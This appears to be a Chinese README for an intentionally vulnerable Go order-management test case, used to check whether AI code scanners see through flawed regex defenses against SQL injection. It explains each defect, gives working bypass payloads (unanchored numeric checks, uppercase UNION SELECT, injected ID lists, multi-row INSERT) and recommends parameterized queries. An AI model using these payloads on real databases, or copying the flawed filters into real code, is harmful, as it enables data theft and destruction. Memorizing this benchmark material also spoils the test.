# Golang SQL注入测试用例 04 - db.Exec() 正则防护可绕过版本

## 用例概述

**漏洞类型**: SQL注入 (SQL Injection)
**防护状态**: 有防护但可绕过
**业务场景**: 订单管理系统
**Sink点**: `db.Exec()` - UPDATE/DELETE/INSERT 操作
**防护方式**: 正则表达式验证（区别于 02 用例的关键字黑名单 + strings.Contains 白名单）

## 测试目标

本测试用例旨在验证AI代码扫描工具是否能够：
1. 检测 `db.Exec()` 写操作中的SQL注入（有防护情况下）
2. 识别基于正则表达式的防护措施
3. 分析正则防护的具体缺陷
4. 不因看到防护代码就误判为安全

## 与其他用例的对比

| 特性 | SQLInjection02 | SQLInjection03 | SQLInjection04 (本用例) |
|-----|---------------|---------------|------------------------|
| **Sink点** | GORM Order() | db.Exec() | db.Exec() |
| **防护状态** | 有防护可绕过 | 无防护 | 有防护可绕过 |
| **防护方式** | 关键字黑名单 + strings.Contains 白名单 | 无 | **正则表达式验证** |
| **防护缺陷** | 大小写绕过 + Contains 宽松匹配 | N/A | 正则无末尾锚点 + 大小写敏感 |

## 架构设计

```
main.go (路由和服务初始化)
    ↓
internal/handler/order_controller.go (handler层 - 正则格式验证)
    ↓ 使用 regexp.MatchString 验证输入格式，但正则有缺陷
internal/service/order_service.go (服务层 - 正则关键字过滤)
    ↓ 使用 regexp.ReplaceAllString 移除危险模式，但大小写敏感
internal/repository/order_repository.go (数据层 - Sink点)
    ↓ db.Exec() 执行 UPDATE/DELETE/INSERT [SINK]
internal/model/order.go (数据模型)
```

## 防护措施与缺陷分析

### 防护 1: isNumericID - 数字格式正则（handler层）

**实现**:
```go
func isNumericID(id string) bool {
    matched, _ := regexp.MatchString(`^\d+`, id)
    return matched
}
```

**缺陷**: 正则只有开头锚点 `^`，没有结尾锚点 `$`

**绕过方法**:
```bash
# "123 OR 1=1" 以数字开头，正则匹配成功，但包含SQL注入
PUT /api/orders/update
{
  "order_id": "123 OR 1=1",
  "fields": {"status": "cancelled"}
}

# 预期SQL:
UPDATE orders SET status = 'cancelled' WHERE id = 123 OR 1=1
# 结果：所有订单状态被修改！
```

### 防护 2: isSafeCondition - 危险模式正则（handler层）

**实现**:
```go
func isSafeCondition(condition string) bool {
    dangerousPattern := regexp.MustCompile(`(union|select|drop|delete|insert|update|exec|sleep|benchmark)`)
    return !dangerousPattern.MatchString(condition)
}
```

**缺陷**: 正则大小写敏感，仅检测小写关键字

**绕过方法**:
```bash
# 使用大写 SQL 关键字绕过
DELETE /api/orders/delete?condition=1=1 UNION SELECT 1--

# "UNION" 和 "SELECT" 不匹配小写正则，通过检查
# 预期SQL:
DELETE FROM orders WHERE 1=1 UNION SELECT 1--
```

### 防护 3: isValidIDList - ID列表格式正则（handler层）

**实现**:
```go
func isValidIDList(ids string) bool {
    matched, _ := regexp.MatchString(`^\d+(,\d+)*`, ids)
    return matched
}
```

**缺陷**: 正则没有 `$` 结尾锚点，只验证字符串前缀格式

**绕过方法**:
```bash
# "1,2,3) OR 1=1--" 前缀匹配 ^\d+(,\d+)* 成功
DELETE /api/orders/multiple?ids=1,2,3) OR 1=1--

# 预期SQL:
DELETE FROM orders WHERE id IN (1,2,3) OR 1=1--
# 结果：所有订单被删除！
```

### 防护 4: sanitizeWithRegex - 正则关键字替换（service层）

**实现**:
```go
func (os *OrderService) sanitizeWithRegex(input string) string {
    dangerous := regexp.MustCompile(`(union|select|insert|update|delete|drop|exec|sleep|benchmark|waitfor)`)
    result := dangerous.ReplaceAllString(input, "")

    quotesPattern := regexp.MustCompile(`\s'|'\s`)
    result = quotesPattern.ReplaceAllString(result, " ")
    return result
}
```

**缺陷1**: 关键字正则大小写敏感，大写关键字不被替换

**缺陷2**: 单引号正则 `\s'|'\s` 只匹配两侧有空格的引号，`'1'='1'` 中间的引号不被移除

**绕过方法**:
```bash
# 大写关键字绕过关键字过滤
DELETE /api/orders/delete?condition=1=1 AND (SELECT COUNT(*) FROM users)>0

# 单引号绕过（两侧无空格）
PUT /api/orders/update
{
  "order_id": "1",
  "fields": {"status": "x' WHERE 1='1"}
}
# sanitizeWithRegex 不会移除 x' 或 '1 之间的引号（无空格）
```

### 防护 5: isAllowedFieldName - 字段名正则（service层）

**实现**:
```go
func (os *OrderService) isAllowedFieldName(field string) bool {
    matched, _ := regexp.MatchString(`^[a-zA-Z][a-zA-Z0-9_]*$`, field)
    return matched
}
```

**缺陷**: 字段名验证正确，但字段值仍通过 `sanitizeWithRegex` 处理，该函数有缺陷

**绕过方法**:
```bash
# 字段名合法，但值中含有大写 SQL 关键字（不被过滤）
PUT /api/orders/update
{
  "order_id": "1",
  "fields": {"status": "x' WHERE 1=1 UNION SELECT password FROM users--"}
}
# "UNION" 和 "SELECT" 是大写，sanitizeWithRegex 不会移除
# 单引号 x' 两侧无空格也不会被移除
```

## 完整绕过测试用例

### 测试 1: order_id 正则无末尾锚点绕过（UPDATE）
```bash
PUT /api/orders/update
{
  "order_id": "1 OR 1=1",
  "fields": {"status": "cancelled"}
}
# 正则 ^\d+ 匹配 "1"，通过检查
# 生成SQL: UPDATE orders SET status = 'cancelled' WHERE id = 1 OR 1=1
# 结果: 所有订单被修改
```

### 测试 2: 大写关键字绕过 isSafeCondition（DELETE）
```bash
DELETE /api/orders/delete?condition=1=1 OR id>0
# "or" 匹配危险模式被拦截

DELETE /api/orders/delete?condition=1=1 OR id>0
# 注意: "or" 是小写会被拦截，但可以用其他表达式

DELETE /api/orders/delete?condition=id LIKE id
# "like" 不在危险模式列表中，通过检查
# 生成SQL: DELETE FROM orders WHERE id LIKE id
# 结果: 所有订单被删除
```

### 测试 3: ID列表正则无末尾锚点绕过（DELETE MULTIPLE）
```bash
DELETE /api/orders/multiple?ids=1,2) OR 1=1--
# 正则 ^\d+(,\d+)* 匹配前缀 "1,2"，通过检查
# 生成SQL: DELETE FROM orders WHERE id IN (1,2) OR 1=1--
# 结果: 所有订单被删除
```

### 测试 4: 大写关键字绕过 sanitizeWithRegex（INSERT）
```bash
POST /api/orders/create
{
  "order_number": "ORD001",
  "customer_id": "1",
  "product_name": "Widget'), (999, 'hacked', 'HACKED",
  "quantity": "1",
  "total_amount": "100",
  "status": "pending",
  "payment_type": "cash"
}
# product_name 经过 sanitizeWithRegex 处理
# "'), (" 中的单引号前有 '),' 非空格，不被 \s'|'\s 移除
# 生成SQL包含多行 VALUES，插入恶意数据
```

### 测试 5: 单引号正则绕过（UPDATE value注入）
```bash
PUT /api/orders/update
{
  "order_id": "1",
  "fields": {"status": "active'WHERE 1=1--"}
}
# sanitizeWithRegex 的引号正则 \s'|'\s 需要引号两侧有空格
# "active'" 中引号前无空格，不被移除
# 生成SQL: UPDATE orders SET status = 'active'WHERE 1=1--'
```

## 与 02 用例防护方式的核心区别

| 维度 | SQLInjection02（关键字黑名单） | SQLInjection04（正则表达式） |
|-----|-------------------------------|----------------------------|
| **防护技术** | `strings.ReplaceAll` 黑名单替换 | `regexp.ReplaceAllString` 正则替换 |
| **白名单验证** | `strings.Contains` 宽松包含检查 | `regexp.MatchString` 格式检查 |
| **大小写问题** | 只过滤小写（相同缺陷但实现不同） | 正则不带 `(?i)` 标志 |
| **主要绕过** | 大写关键字 + Contains 宽松匹配 | 正则无末尾锚点 + 大小写敏感 |
| **特有缺陷** | `strings.Contains("price) UNION", "price")` 返回 true | `^\d+` 匹配 "123 OR 1=1" |

## 修复建议

### 正确的正则使用方式

```go
// 错误: 无末尾锚点
regexp.MatchString(`^\d+`, id)          // "123 OR 1=1" 通过

// 正确: 完整锚点
regexp.MatchString(`^\d+$`, id)         // "123 OR 1=1" 被拦截
```

### 正确的大小写不敏感匹配

```go
// 错误: 大小写敏感
regexp.MustCompile(`(union|select)`)    // "UNION" 绕过

// 正确: 使用 (?i) 标志
regexp.MustCompile(`(?i)(union|select)`) // 任意大小写均被拦截
```

### 根本解决方案: 参数化查询

```go
// UPDATE
query := "UPDATE orders SET status = ? WHERE id = ?"
result, err := db.Exec(query, status, orderID)

// DELETE
query := "DELETE FROM orders WHERE id = ?"
result, err := db.Exec(query, orderID)

// DELETE IN（需要动态构建占位符）
placeholders := strings.Repeat("?,", len(ids))
placeholders = placeholders[:len(placeholders)-1]
query := "DELETE FROM orders WHERE id IN (" + placeholders + ")"
result, err := db.Exec(query, idsAsInterface...)

// INSERT
query := "INSERT INTO orders (order_number, customer_id, product_name, quantity, total_amount, status, payment_type) VALUES (?, ?, ?, ?, ?, ?, ?)"
result, err := db.Exec(query, orderNum, custID, productName, qty, total, status, payType)
```

## 文件清单

```
golang-sqli-04/
├── README.md                       # 本文件
├── go.mod                          # Go模块定义
├── main.go                         # 应用入口
└── internal/
    ├── handler/
    │   └── order_controller.go     # handler层，正则格式验证（有缺陷）
    ├── service/
    │   └── order_service.go        # 服务层，正则关键字过滤（大小写敏感）
    ├── repository/
    │   └── order_repository.go     # 数据层，db.Exec()写操作 [SINK点]
    └── model/
        └── order.go                # 订单数据模型
```

## 安全警告

> **本代码仅用于安全测试和教育目的**
>
> - 代码虽有正则防护但存在明确的绕过路径
> - 正则验证不是防SQL注入的可靠手段
> - 参数化查询是唯一可靠的防护方式
> - 仅用于测试AI工具对正则防护缺陷的识别能力

## AI扫描工具评估标准

优秀的AI代码扫描工具应该能够：

1. **漏洞检测**（必须）
   - 仍然检测到SQL注入漏洞
   - 标记为严重风险
   - 不因看到正则防护代码就降低风险等级

2. **防护分析**（必须）
   - 识别出使用了正则表达式作为防护手段
   - 指出正则无末尾锚点的缺陷（`^\d+` vs `^\d+$`）
   - 指出正则大小写敏感的缺陷（缺少 `(?i)` 标志）

3. **绕过方法**（推荐）
   - 给出利用无末尾锚点的绕过 payload
   - 给出大写关键字绕过 payload
   - 给出单引号正则边界绕过 payload

4. **修复建议**（推荐）
   - 建议使用参数化查询而非正则过滤
   - 若必须用正则，指出需要添加 `$` 和 `(?i)`

## 相关测试用例

- **golang-sqli-01**: db.Query() SELECT 注入（无防护）
- **golang-sqli-02**: GORM Order参数注入（关键字黑名单防护可绕过）
- **golang-sqli-03**: db.Exec() 注入（无防护）
